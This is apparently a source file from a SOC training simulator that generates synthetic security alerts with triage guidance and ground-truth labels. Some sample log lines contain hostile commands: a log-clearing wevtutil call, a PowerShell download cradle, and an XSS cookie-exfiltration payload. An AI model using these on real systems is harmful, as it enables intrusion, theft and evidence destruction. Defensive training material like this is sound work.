      description: `Windows Security log on ${victimHost} was manually CLEARED (Event 1102) by ${victimUser} — an account with no administrative justification to do so. The clearance follows credential-dump indicators on the same host (LSASS handle access) by ${rr(4, 20)} minutes, and no change ticket covers it. The audit trail on this host is now broken from the clearance instant.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(1)} event=1102 host="${victimHost}" "The audit log was cleared" subject="${victimUser}" | prior_signal="lsass.exe handle access (Sysmon EID 10, ${logTs(rr(240, 1200))})" via="wevtutil cl Security" change_ticket=NONE trail=broken retention="forwarder copies intact"`,
      mitreId: 'T1685.005', mitreName: 'Disable or Modify Tools: Clear Windows Event Logs', mitreTactic: 'Defense Impairment',
      groundTruth: 'True Positive',
      triageGuide: 'A clean crime scene is the loudest alarm there is. Identify WHO cleared it and WHAT ran in the minutes before (the pre-clearance events survived in the forwarder copy — attackers clear local logs, not the SIEM). Freeze the host for forensics.',
      why: 'Manual Security-log clearance right after LSASS access is textbook evidence destruction by an intruder who knows they were logged. The combination converts a suspicious access into a confirmed, sophisticated breach response.',
      actions: ['Isolate the host via EDR — preserve memory BEFORE reboot', 'Recover pre-clearance events from the SIEM/forwarder copies', 'Identify every action the clearing account performed that day', 'Treat the account as compromised — reset + revoke', 'Enable log-forwarding tamper alerts estate-wide'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'ti-ip-match', type: 'Threat Intel Match', source: 'NDR', severity: 'High', weight: 5,
    gen: (ctx) => {
      const dstPort = pick([80, 443, 8080])
      const c2Ip = ext(ctx)
      const intIp = int(ctx)
      const victimHost = host(ctx)
      const listedDaysAgo = rr(3, 40)
      return {
      type: 'Threat Intel Match', source: 'NDR', severity: 'High',
      title: 'Outbound Connection to Threat-Intel Flagged IP',
      description: `Threat-intel correlation matched sustained outbound traffic from ${victimHost} to ${c2Ip} — listed by EmergingThreats as known C2 infrastructure (first listed ${listedDaysAgo} days ago, confidence High). The contact pattern spans ${rr(2, 5)} days with periodic check-ins, not a single stray packet. ${pick(['rundll32.exe', 'svchost.exe'])} is the initiating process per EDR correlation.`,
      srcIP: intIp, dstIP: c2Ip, srcPort: eport(), dstPort, protocol: 'TCP',
      hostname: victimHost, username: user(ctx),
      rawLog: `ts=${logTs(2)} ndr ti_match src=${intIp} dst=${c2Ip}:${dstPort} direction=outbound ti=[EmergingThreats:known C2 infrastructure (High); AlienVault OTX:Cobalt Strike team-server] first_seen="${logTs(rr(172800, 432000))}" connections=${rr(40, 900)} last_listed="${listedDaysAgo}d ago" initiator="rundll32.exe (injected)"`,
      mitreId: 'T1071', mitreName: 'Application Layer Protocol', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'Direction decides everything: OUTBOUND to a listed C2 IP means the internal host is compromised (inbound scans that get dropped are just internet noise). Check how long the contact has run and which process owns it before you block.',
      why: 'Multi-day periodic contact with verified C2 infrastructure, initiated by a process that should never open sockets (rundll32), is an active implant checking in. This is confirmed compromise — the host needs isolation, not just an IP block.',
      actions: ['Block the C2 IP at the perimeter + proxy', 'Isolate the host via EDR (memory first)', 'Identify the injected process and extract its config', 'Estimate dwell time from first-seen telemetry', 'Hunt the C2 IP across the whole estate for other victims'],
      enrichment: enrichmentFor('c2'),
      }
    },
  },
  {
    key: 'phish-campaign', type: 'Phishing', source: 'Email Gateway', severity: 'High', weight: 4,
    gen: (ctx) => {
      const d = dom(ctx)
      const recipientCount = rr(28, 40)
      const clickCount = rr(3, 7)
      const victimUser = user(ctx)
      return {
      type: 'Phishing', source: 'Email Gateway', severity: 'High',
      title: `Multi-Recipient Suspicious URL Clicks (${recipientCount} Recipients)`,
      description: `Gateway retrospective sweep identified a credential-phishing campaign ("Urgent: verify your mailbox") delivered to ${recipientCount} internal mailboxes from a single sender infrastructure. Web proxy correlation shows ${clickCount} users actually navigated to the credential page, and 1 user's session submitted a POST (likely credentials) to the look-alike domain ${d} before the block.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'mail-gateway', username: victimUser,
      rawLog: `ts=${logTs(4)} seg campaign_sweep sender="it-notifications@${d}" subject="Urgent: verify your mailbox" recipients=${recipientCount} delivered_pre_quarantine=true | proxy_clicks=${clickCount} users cred_submit=1 user=${victimUser} url="https://${d}/login" ti=[OpenPhish:credential harvesting] spf=fail dmarc=fail purge="in progress (policies)"`,
      mitreId: 'T1566', mitreName: 'Phishing', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'L1 blocks the link; the real work is the blast radius: enumerate every recipient (gateway trace), every clicker (proxy logs for the URL), and — critical — the cred submitter, whose password must be treated as burned. Purge the mail and watch those accounts for foreign sign-ins.',
      why: 'Campaign impact analysis is scope work: the delivered count is the victim pool, the proxy-confirmed clicks are the exposed set, and the cred submitter is already compromised. Each ring needs a different action — purge, monitor, and reset respectively.',
      actions: ['Purge the message from all mailboxes (gateway action)', 'Force password reset + session revocation for the cred submitter', 'Monitor the clickers for sign-in anomalies for 72h', 'Block the sender domain + look-alike URL at gateway and proxy', 'Report the domain for takedown (registrar abuse)'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  {
    key: 'smb-worm', type: 'Lateral Movement', source: 'NDR', severity: 'Critical', weight: 2,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const count = rr(40,120)
      const smallCount = rr(3,9)
      const smallCount2 = rr(4,8)
      return {
      type: 'Lateral Movement', source: 'NDR', severity: 'Critical',
      title: 'High-Volume East-West SMB (TCP/445) Propagation Pattern',
      description: `NDR detected ${victimHost} sweeping port 445 across ${count} internal hosts in ${smallCount} minutes, followed by successful SMB session establishment and identical payload writes on ${smallCount2} hosts so far. Traffic shape (write-heavy, same file size) matches self-propagating malware (EternalBlue/WannaCry-family share-dropping). Spread is ACTIVE — host count is climbing.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 445, protocol: 'SMB',
      hostname: victimHost, username: user(ctx),
      rawLog: `ts=${logTs(1)} ndr event=smb_propagation src=${srcIntIp} targets_scanned=${count} dst_port=445 window_min=${smallCount} sessions_established=${smallCount2} infected=["10.0.2.10","192.168.1.50","10.0.3.100","172.16.0.10"] payload_write="same file size ${rr(180, 420)}KB each" exploit_sig="MS17-010 probe pattern" spread=ACTIVE conf=${rr(93, 99)}`,
      mitreId: 'T1570', mitreName: 'Lateral Tool Transfer', mitreTactic: 'Lateral Movement',
      groundTruth: 'True Positive',
      triageGuide: 'This is an outbreak, not an incident on one box: identify patient zero chronologically (first execution of the hash), quarantine ALL matching hosts simultaneously via EDR, then check SMB exposure and patch level between them.',
      why: 'Sweeping 445 followed by identical payload writes on multiple hosts is automated propagation — each new infection repeats the cycle. Human-driven movement does not look like this. Containment speed determines whether this is 8 hosts or 80.',
      actions: ['SEV-1: quarantine ALL hosts with the hash simultaneously (EDR group action)', 'Identify patient zero + initial access vector', 'Block SMB (445) workstation-to-workstation at the VLAN firewall', 'Push the file hash to the EDR global blocklist', 'Verify SMBv1/MS17-010 patch status across the estate'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'service-install', type: 'Persistence', source: 'SIEM', severity: 'High', weight: 4,
    gen: (ctx) => {
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Persistence', source: 'SIEM', severity: 'High',
      title: 'New SYSTEM Service Created from Temp Path (Event ID 7045)',
      description: `Event 7045: new service "WinMonSvc" installed on ${victimHost} with ImagePath C:\\Windows\\Temp\\${hex(7)}.exe — an unsigned binary in a user-writable path, running as LOCAL SYSTEM, auto-start. The install command (sc.exe create) traces to a user session, not software deployment, and no change ticket exists. The binary has 0-day prevalence.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} event=7045 host="${victimHost}" service="WinMonSvc" image="C:\\Windows\\Temp\\${hex(7)}.exe" type="own process" start=auto account=LocalSystem installed_by="${victimUser}" via="sc.exe create WinMonSvc binPath=..." signed=false prevalence="0 days (virgin hash)" change_ticket=NONE hash=${hex(64)}`,
      mitreId: 'T1543.003', mitreName: 'Create or Modify System Process: Windows Service', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'Three checks decide it: ImagePath (Temp/user-writable = bad), signature (unsigned = bad), creator (user session vs deployment tool). Sandbox the binary, check what it does on start, and find what installed it (process 4688 around the event).',
      why: 'Services run before user logon and with SYSTEM rights — installing one from Temp via sc.exe is the standard persistence/privilege play. Legitimate software installs services from Program Files with signed binaries and change records; this has none of those.',
      actions: ['Stop + disable the service (preserve binary for forensics)', 'Hash + sandbox the ImagePath binary; block the hash', 'Estate-hunt the service name + binary hash everywhere', 'Pull Event 4688 around install time to identify the installer', 'Audit who has local admin on the server'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'rdp-unusual-source', type: 'Lateral Movement', source: 'SIEM', severity: 'High', weight: 4,
    gen: (ctx) => {
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Lateral Movement', source: 'SIEM', severity: 'High',
      title: 'RDP into domain controller from non-jump-box workstation',
      description: `Event 4624 LogonType 10 (RemoteInteractive): ${victimUser} established an RDP session on dc-01 from ${victimHost} — a standard workstation OUTSIDE the admin jump-box subnet. The account has domain-admin rights, the session began ${rr(2, 6)} minutes after an anomalous authentication on the same workstation, and no change record covers interactive access to the DC.`,
      srcIP: intIp, dstIP: '10.0.1.10', srcPort: eport(), dstPort: 3389, protocol: 'TCP',
      hostname: 'dc-01', username: victimUser,
      rawLog: `ts=${logTs(1)} event=4624 logon_type=10 dst_host="dc-01" user="${victimUser}" src=${intIp} src_host="${victimHost}" src_class=workstation dst_class=domain_controller auth=Kerberos elevation=token_elevated | policy="RDP allowed ONLY from bastion-host subnet 10.0.9.0/24" prior_anomaly="auth anomaly on src ${logTs(360)}" change_ticket=NONE`,
      mitreId: 'T1021.001', mitreName: 'Remote Services: Remote Desktop Protocol', mitreTactic: 'Lateral Movement',
      groundTruth: 'True Positive',
      triageGuide: 'RDP into a DC is normal from the jump box and an incident from anywhere else. Check what the session DID (4720/4732/7045 on the DC during the session), whether the workstation itself is compromised, and whether cached creds put the domain at risk.',
      why: 'Interactive (Type 10) access to a domain controller from a user workstation violates tiering and exposes DC-local credentials to a potentially infected machine. Combined with a prior auth anomaly on the source, this reads as attacker lateral movement to the identity plane.',
      actions: ['Terminate the RDP session on dc-01 now', 'Treat the workstation as compromised — isolate + triage', 'Review all DC changes made during the session window', 'Reset the account + verify no new accounts/tasks on the DC', 'Enforce the jump-box-only RDP policy (GPO/firewall)'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'malware-outbreak', type: 'Malware', source: 'EDR', severity: 'Critical', weight: 2,
    gen: (ctx) => {
      const sha = hex(64)
      const c2Ip = ext(ctx)
      const hostCount = rr(5, 9)
      const vtCount = rr(38, 61)
      const windowMin = rr(30, 220)
      return {
      type: 'Malware', source: 'EDR', severity: 'Critical',
      title: `Unverified File Hash Executed Across ${hostCount} Hosts`,
      description: `Hash-hunt on SHA256 ${sha.slice(0, 16)}… (Trojan loader, VT ${vtCount}/70, virgin 3 days ago) returned executions on ${hostCount} distinct endpoints within ${windowMin} minutes, always from C:\\Windows\\Temp\\. Execution pattern: all-morning cluster (deployment tool?) then staggered spread — consistent with push-then-worm distribution. Host count is rising; global scoping is required.`,
      srcIP: int(ctx), dstIP: c2Ip, srcPort: eport(), dstPort: 443, protocol: 'TCP',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `ts=${logTs(2)} edr hash_hunt sha256=${sha} hosts=${hostCount} window_min=${windowMin} paths_seen=["C:\\Windows\\Temp\\\\"] family="Trojan.Loader (ConfuserEx)" vt=${vtCount}/70 first_seen_globally="3d ago" patient_zero="eng-wks-08 ${logTs(12600)}" spread="staggered — worm-capable" beacons=["${c2Ip}:443"] status=SPREADING`,
      mitreId: 'T1204.002', mitreName: 'User Execution: Malicious File', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'One detection is a host; N detections is an outbreak. Run the batch query for the hash across the whole estate, sort executions chronologically to find patient zero and the vector, then push a GLOBAL quarantine — not host-by-host.',
      why: 'The same virgin-hash binary executing on many endpoints in a short window means fleet-wide delivery (hijacked deployment tool) or active self-propagation. Per-host cleanup loses the race — scoping + simultaneous quarantine is the only winning move.',
      actions: ['Global EDR quarantine of ALL hosts with the hash', 'Identify patient zero + initial delivery vector', 'Block the hash estate-wide + the beacon destinations', 'Check for hijacked software deployment (SCCM/Intune) jobs', 'Exec-review on untouched hosts sharing the same path pattern'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
]

// ============================================================
// v10 EXPANDED CATALOGUE — remaining categories:
// BEC, spoofing, MFA fatigue, suspicious PowerShell, persistence
// (task / autorun / rogue account), XSS, API abuse, cloud login,
// public storage, mass download, insider privilege misuse
// ============================================================
const CATALOGUE_TEMPLATES: AlertTemplate[] = [
  {
    key: 'bec', type: 'BEC', source: 'Email Gateway', severity: 'High', weight: 5,
    gen: (ctx) => ({
      type: 'BEC', source: 'Email Gateway', severity: 'High',
      title: 'Executive Display-Name Mismatch on Wire Transfer Request',
      description: 'Gateway flagged a display-name spoof of the CEO ("Jonathan Frasier") sent from the look-alike domain corp-ceo.net to finance staff. No malware — pure social engineering with urgent wire instructions and a reply-to address on a consumer mail provider. Text-only BEC defeats attachment sandboxing; detection relies on display-name and reply-to analysis.',
      srcIP: ext(ctx), dstIP: '10.0.1.5', srcPort: 587, dstPort: 25, protocol: 'SMTP',
      hostname: 'mail-gateway', username: user(ctx),
      rawLog: `ts=${logTs(6)} from="Jonathan Frasier (CEO) <j.frasier@corp-ceo.net>" reply_to="payments.urgent@proton.me" recipients=2 subject="URGENT: Process this wire before 3PM — confidential" display_name_spoof="CEO (real: j.frasier@corp.example)" lookalike_distance=0.11 spf=fail dkim=none dmarc=fail delivery_status="delivered" threatcat="bec"`,
      mitreId: 'T1534', mitreName: 'Internal Spearphishing', mitreTactic: 'Lateral Movement',
      groundTruth: 'True Positive',
      triageGuide: 'No payload to detonate — the attack IS the message. Verify the display-name spoof and reply-to mismatch, confirm who received it, and make sure finance does NOT process the payment. This is a fraud-prevention case as much as a security one.',
      why: 'A look-alike domain (0.11 edit distance from corp.example) spoofing an executive, with a reply-to on a consumer provider and failed authentication, is the canonical BEC pattern. Wire fraud losses are irreversible — urgency pressure ("before 3PM") is the manipulation tell.',
      actions: ['Contact finance recipients by phone — confirm NO payment was processed', 'Purge the message from all mailboxes', 'Block corp-ceo.net and the reply-to address', 'Alert finance team about executive-impersonation pattern', 'Verify the real CEO did not send it (out-of-band check)'],
      enrichment: enrichmentFor('phishing'),
    }),
  },
  {
    key: 'email-spoofing', type: 'Spoofing', source: 'Email Gateway', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const victimUser = user(ctx)
      const attackerDomain = dom(ctx)
      const smallCount = rr(6,14)
      return {
      type: 'Spoofing', source: 'Email Gateway', severity: 'Medium',
      title: 'Inbound SPF Failure with Internal Display-Name Match',
      description: `Gateway rejected-and-quarantined ${smallCount} messages spoofing the IT support identity (it-support@ look-alike of ${attackerDomain}) claiming mailbox quota issues. One user RELEASED a quarantined message from quarantine digest — that message now sits in an inbox. Authentication: SPF fail, DKIM none, DMARC fail (p=none policy — spoofing not enforced).`,
      srcIP: ext(ctx), dstIP: '10.0.1.5', srcPort: 587, dstPort: 25, protocol: 'SMTP',
      hostname: 'mail-gateway', username: victimUser,
      rawLog: `ts=${logTs(5)} spf=fail dkim=none dmarc=fail policy=p=none from="it-support@${attackerDomain}" volume=${smallCount} action=quarantine released_by="${victimUser}@corp.example" released_count=1 lookalike_domain="registered ${rr(2, 20)} days ago"`,
      mitreId: 'T1656', mitreName: 'Impersonation', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'The gateway did its job — the risk is the user RELEASE of the quarantined message. Find what the released message asks for (link? credential request?) and act on that specific user. Also flag the DMARC p=none policy gap.',
      why: 'A freshly registered look-alike domain with failed authentication is hostile infrastructure. The p=none DMARC policy means spoofed mail is flagged but NOT rejected — the one released message is now a live phishing attempt in an inbox.',
      actions: ['Delete the released message from the user mailbox', 'Confirm the user did not click/submit anything (proxy check)', 'Block the look-alike domain at gateway + DNS', 'Raise DMARC policy to p=quarantine → p=reject', 'Pre-populate quarantine digest warnings for users'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  {
    key: 'mfa-fatigue', type: 'MFA Fatigue', source: 'IAM', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      const extIp = ext(ctx)
      const victimUser = user(ctx)
      return {
      type: 'MFA Fatigue', source: 'IAM', severity: 'Medium',
      title: 'Repeated MFA Push Denials Followed by Approval',
      description: `Identity provider flagged MFA push fatigue against ${victimUser}: 8 authenticator pushes in 4 minutes from ${geo}-based sessions using a CORRECT password. The user denied 7 pushes, then approved the 8th — likely to stop the harassment. The attacker now has an authenticated session.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'azure-ad / SSO', username: victimUser,
      rawLog: `{"ts":"${logTs(1)}","event":"mfa_fatigue_detected","user":"${victimUser}","pushes":8,"window_minutes":4,"denied":7,"approved":"8th push","password_correct":true,"src":"${extIp}","risk":"high","pattern":"push_bombing_then_success"}`,
      mitreId: 'T1621', mitreName: 'Multi-Factor Authentication Request Generation', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'The password being CORRECT means a credential leak; the approval means the session is compromised. Revoke sessions before resetting, and ask the user what they saw — their report matters for the incident record.',
      why: 'MFA fatigue succeeds because users approve pushes to make them stop. Seven denials followed by an approval within 4 minutes is not a user changing their mind — it is coercion. The 8th approval hands the attacker a valid session token.',
      actions: ['Revoke all sessions + refresh tokens for the user', 'Force password reset (password is leaked)', 'Interview the user: did they approve? what device prompts showed?', 'Investigate how the password leaked (credential dump check)', 'Consider number-matching MFA for the tenant'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }),
      }
    },
  },
  {
    key: 'suspicious-powershell', type: 'Suspicious PowerShell', source: 'EDR', severity: 'High', weight: 6,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Suspicious PowerShell', source: 'EDR', severity: 'High',
      title: 'Encoded PowerShell spawned by Office document',
      description: `EDR script-block logging captured an encoded (-enc) PowerShell payload spawned by WINWORD.EXE on ${victimHost} under user ${victimUser}. The decoded script performs AD group enumeration and a staged download. AMSI was tampered with in 1 of 3 executions.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(3)} edr host=${victimHost} user=${victimUser} parent=WINWORD.EXE proc=powershell.exe cmdline="powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ..." decoded="IEX(New-Object Net.WebClient).DownloadString('hxxps://${dom(ctx)}/st.ps1'); net group 'Domain Admins' /domain" amsi_tamper=1/3 scriptblock_id=${hex(8)}`,
      mitreId: 'T1059.001', mitreName: 'PowerShell', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Office → PowerShell with encoding is a classic malicious chain. Decode + sandbox the script, block the download URL, and hunt the scriptblock hash estate-wide. Check whether the second stage landed.',
      why: 'Legitimate Office automation does not spawn hidden encoded PowerShell. The decoded content (IEX download cradle + AD enumeration) is offensive tooling; the AMSI tamper attempt shows deliberate evasion.',
      actions: ['Isolate the workstation via EDR (keep running for memory)', 'Block the download URL + domain at proxy/DNS', 'Hunt the scriptblock hash across the estate', 'Reset credentials of the logged-in user', 'Review Office macro policy — why did the document run?'],
      enrichment: enrichmentFor('c2'),
      }
    },
  },
  {
    key: 'persistence-sched-task', type: 'Persistence', source: 'EDR', severity: 'High', weight: 4,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Persistence', source: 'EDR', severity: 'High',
      title: 'Scheduled task created by unsigned binary in user-writable path',
      description: `EDR flagged creation of scheduled task "\\Updates\\SysTrim" on ${victimHost} executing an unsigned binary from a user-writable path every 15 minutes. The creating process chain traces back to a script host, not software deployment. No matching change ticket exists.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} edr host=${victimHost} event=scheduled_task_created task="\\Updates\\SysTrim" action="C:\\Users\\${victimUser}\\AppData\\Roaming\\SysTrim\\updater.exe" trigger="every 15m" creator="${victimUser}" signed=false path_writable=user creator_chain="cscript.exe → schtasks.exe" change_ticket=NONE hash=${hex(64)}`,
      mitreId: 'T1053.005', mitreName: 'Scheduled Task/Job: Scheduled Task', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'Three red flags compound: unsigned binary, user-writable path, no change ticket. Sandbox the binary, check C2 callbacks from the host, then hunt the task name and binary hash across the estate.',
      why: 'Scheduled tasks survive reboots and run with the creator\u2019s privileges — ideal persistence. Software deployment uses SYSTEM paths and signed binaries with change records; an unsigned user-path binary on a 15-minute trigger is attacker infrastructure.',
      actions: ['Disable (not delete) the task — preserve forensic state', 'Sandbox + hash the binary; block the hash', 'Isolate host if binary shows C2 behavior', 'Estate-hunt: same task name + binary hash everywhere', 'Identify the creator process chain origin'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'registry-autorun', type: 'Persistence', source: 'EDR', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Persistence', source: 'EDR', severity: 'Medium',
      title: 'New HKCU Run key pointing to user-writable executable',
      description: `EDR detected a new autorun value "OneDriveSyncUpdate" under HKCU Run on ${victimHost} pointing to an executable in AppData. The binary is unsigned, has 1-day prevalence (virgin hash), and mimics the naming of legitimate OneDrive components. No prior alerts on this host.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} edr host=${victimHost} event=registry_runkey_add key="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" value="OneDriveSyncUpdate" data="C:\\Users\\${victimUser}\\AppData\\Roaming\\Microsoft\\Sync\\onedrivesync.exe" signed=false prevalence=1day hash=${hex(64)} impersonates="Microsoft OneDrive"`,
      mitreId: 'T1547.001', mitreName: 'Registry Run Keys / Startup Folder', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'Run-key masquerading as OneDrive is a known TTP. The virgin hash plus user-writable install path tips this to malicious — but verify: compare the binary against the real OneDrive path (C:\\Program Files\\Microsoft OneDrive) and check for delivery-vector alerts.',
      why: 'Legitimate OneDrive NEVER autostarts from AppData via HKCU. Virgin prevalence (hash seen nowhere before) plus a mimicking name is deliberate masquerading — T1036 — layered on T1547.001 persistence.',
      actions: ['Sandbox the binary; extract C2 config', 'Remove the Run key + binary AFTER evidence capture', 'Hunt the hash + value name estate-wide', 'Trace the delivery vector (this host had no prior alerts)', 'Block C2 infrastructure extracted from config'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'rogue-account', type: 'Persistence', source: 'SIEM', severity: 'High', weight: 3,
    gen: (ctx) => {
      const intIp = int(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Persistence', source: 'SIEM', severity: 'High',
      title: 'Admin account created outside change process on domain controller',
      description: `Event 4720: account "svc_helper2" created on dc-01 and added to "Domain Admins" (4728) within 90 seconds, by ${victimUser} — from a workstation, outside the PAM workflow. No change ticket matches. The account is excluded from MFA via a modified conditional-access rule.`,
      srcIP: intIp, dstIP: '10.0.1.10', srcPort: eport(), dstPort: 88, protocol: 'Kerberos',
      hostname: 'dc-01', username: victimUser,
      rawLog: `ts=${logTs(1)} event=4720 sam="svc_helper2" by="${victimUser}" src=${intIp} | event=4728 group="Domain Admins" member="svc_helper2" delay=87s | ca_policy_modified="exclude svc_helper2 from MFA" change_ticket=NONE tiering=violated(workstation→DC)`,
      mitreId: 'T1136.002', mitreName: 'Create Account: Domain Account', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'This is post-compromise persistence on the domain itself. Freeze the account, preserve the DC logs, and treat the CREATING account as compromised too. Check what the new account has already done.',
      why: 'Workstation → DC tiering violation plus self-service admin creation plus MFA self-exclusion is the textbook attacker persistence trifecta. Even one element alone warrants investigation; all three confirm hostile control of the identity plane.',
      actions: ['Disable svc_helper2 — do NOT delete (preserve artifacts)', 'Audit all actions taken by svc_helper2 since creation', 'Treat the creating account as compromised — reset + revoke', 'Restore the CA policy change (re-enable MFA scope)', 'Check for other out-of-band accounts created this month'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'xss', type: 'XSS', source: 'WAF', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const count = rr(15,60)
      return {
      type: 'XSS', source: 'WAF', severity: 'Medium',
      title: 'Reflected XSS probes against public web application',
      description: `WAF blocked ${count} reflected-XSS probes against the search and profile endpoints of prod-web-01. Payloads test script injection and event-handler abuse. All requests blocked at the edge; no stored-XSS patterns observed — but 3 requests got HTTP 200 on a probe that normally returns 400, worth verifying.`,
      srcIP: extIp, dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'prod-web-01', username: 'anonymous',
      rawLog: `ts=${logTs(2)} waf=BLOCK src=${extIp} req="GET /search?q=<script>fetch('hxxps://${dom(ctx)}/c?c='+document.cookie)</script>" rule=941100 | count=${count} endpoints="/search,/profile" anomaly="3x HTTP 200 on 941100 probe" ua="Mozilla/5.0 (X11; Linux x86_64) BurpSuite"`,
      mitreId: 'T1059.007', mitreName: 'Command and Scripting Interpreter: JavaScript', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Blocked probes are usually recon, but the 3 HTTP-200 anomalies need verification — a 200 on a malformed probe can mean the input hit a different code path. Check response bodies for reflected payloads and any session-theft callbacks.',
      why: 'Mass XSS probing is reconnaissance for session hijacking — the payload exfiltrates cookies to an attacker collector. Anomalous 200 responses break the "blocked = safe" assumption and require body-level verification, not just rule-match counting.',
      actions: ['Verify the 3 anomalous responses (body reflection check)', 'Review access logs for /c?c= callbacks to the collector domain', 'Block the source + collector domain', 'Confirm output-encoding coverage on search/profile endpoints', 'Add CSP header if absent'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'api-abuse', type: 'API Abuse', source: 'WAF', severity: 'Medium', weight: 4,
    gen: (ctx) => ({
      type: 'API Abuse', source: 'WAF', severity: 'Medium',
      title: 'Credential-stuffing pattern on public API — high 401 rate',
      description: `API gateway flagged ${rr(2, 8) * 1000}+ requests/hour against /api/v2/auth/login from rotating residential IPs, with a 34% 401 rate and 66% of usernames attempting multiple passwords. Pattern matches credential stuffing with a breach list — 12 accounts show successful logins from the same ASN mid-campaign.`,
      srcIP: ext(ctx), dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'api-gateway-01', username: 'multiple',
      rawLog: `ts=${logTs(2)} apigw rate=high src_asn="AS${rr(10000, 65000)} residential-proxy" endpoint=/api/v2/auth/login rpm=${rr(120, 400)} err401_pct=34 distinct_users=${rr(400, 900)} multi_password_users_pct=66 successes_mid_campaign=12 ua="python-requests/2.31" breach_list_pattern=true`,
      mitreId: 'T1110.004', mitreName: 'Brute Force: Credential Stuffing', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'The 12 mid-campaign successes are the incident — everything else is noise. Force reset + revoke sessions for those 12, then apply rate limiting and breached-password protection.',
      why: 'Credential stuffing re-uses breached passwords; per-account lockouts do not stop distributed low-rate attempts. The successes prove the breach list intersects your user base — those accounts are compromised regardless of the campaign noise.',
      actions: ['Force reset + revoke sessions for the 12 successful accounts', 'Apply per-IP + per-account rate limits on the auth endpoint', 'Enable breached-password detection', 'Block the abusive ASN range', 'Notify affected users per policy'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'cloud-suspicious-login', type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High', weight: 4,
    gen: (ctx) => {
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      const extIp = ext(ctx)
      return {
      type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High',
      title: 'Cloud console login from new country without MFA',
      description: `ConsoleLogin for corp-admin succeeded from ${geo} — a location with zero 90-day history — WITHOUT MFA (session followed a fresh CreateAccessKey the previous day). Within 10 minutes the session created another access key and attached AdministratorAccess to a monitoring role. Pattern: takeover + persistence + escalation.`,
      srcIP: extIp, dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'aws-console', username: 'corp-admin',
      rawLog: `{"ts":"${logTs(1)}","event":"ConsoleLogin","user":"corp-admin","src":"${extIp}","geo":"${geo}","mfa":"none","prior":"CreateAccessKey -1d","sequence":["ConsoleLogin","CreateAccessKey(corp-admin)","AttachUserPolicy(AdministratorAccess→new-relic-monitor)"],"risk":"critical"}`,
